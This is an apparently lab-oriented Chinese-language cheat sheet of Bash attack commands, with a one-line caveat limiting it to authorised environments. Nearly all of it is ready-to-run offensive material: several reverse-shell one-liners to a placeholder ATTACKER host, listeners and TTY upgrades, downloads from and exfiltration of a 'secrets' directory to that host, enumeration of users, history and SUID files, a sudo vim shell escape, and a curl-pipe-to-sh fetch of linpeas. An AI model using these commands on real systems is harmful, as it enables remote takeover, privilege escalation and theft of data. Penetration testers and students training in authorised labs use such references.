# Bash 攻擊指令速查

> 僅供本 lab 或明確授權的環境使用。

## 反向 shell（目標端執行）

```bash
# 最常用
bash -i >& /dev/tcp/ATTACKER/4444 0>&1
# 不依賴 /dev/tcp 時的變體
bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
# 用 exec
exec 5<>/dev/tcp/ATTACKER/4444; cat <&5 | while read l; do $l 2>&5; done
```

攻擊端監聽：

```bash
nc -lvnp 4444
# 或
rlwrap -cAr nc -lvnp 4444
```

升級成互動式 TTY：

```bash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z
stty raw -echo; fg
export TERM=xterm-256color
stty rows 40 cols 200
```

## 檔案傳輸

```bash
# 目標端下載
wget http://ATTACKER:8000/tool -O /tmp/tool
curl -o /tmp/tool http://ATTACKER:8000/tool
# 攻擊端
python3 -m http.server 8000
# 上傳回攻擊端（攻擊端 nc 接收）
nc -lvnp 9001 > loot.tar
tar czf - secrets/ | nc ATTACKER 9001
```

## 系統列舉

```bash
id; whoami; uname -a; cat /etc/os-release
sudo -l
find / -perm -4000 -type f 2>/dev/null        # SUID
getcap -r / 2>/dev/null                      # capabilities
crontab -l; ls -la /etc/cron*
cat /etc/passwd | grep -v nologin
ss -tulnp                                    # 監聽埠
ps aux --sort=-%cpu | head
env; history; cat ~/.bash_history
```

## 各種反彈 shell 一行

```bash
nc -e /bin/sh ATTACKER 4444
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER 4444 >/tmp/f
socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:ATTACKER:4444
perl -e 'use Socket;$i="ATTACKER";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("ATTACKER",4444));[os.dup2(s.fileno(),f) for f in (0,1,2)];pty.spawn("/bin/bash")'
```

## 權限提升輔助

```bash
# 找可寫的 cron 腳本
find /etc/cron* -writable 2>/dev/null
# 找可寫 service / PATH 劫持
echo $PATH | tr ':' '\n'
# 常見 GTFOBins，例如 sudo vim
sudo vim -c ':!sh'
```

搭配 `linpeas.sh`：

```bash
curl -L http://ATTACKER:8000/linpeas.sh | sh
```
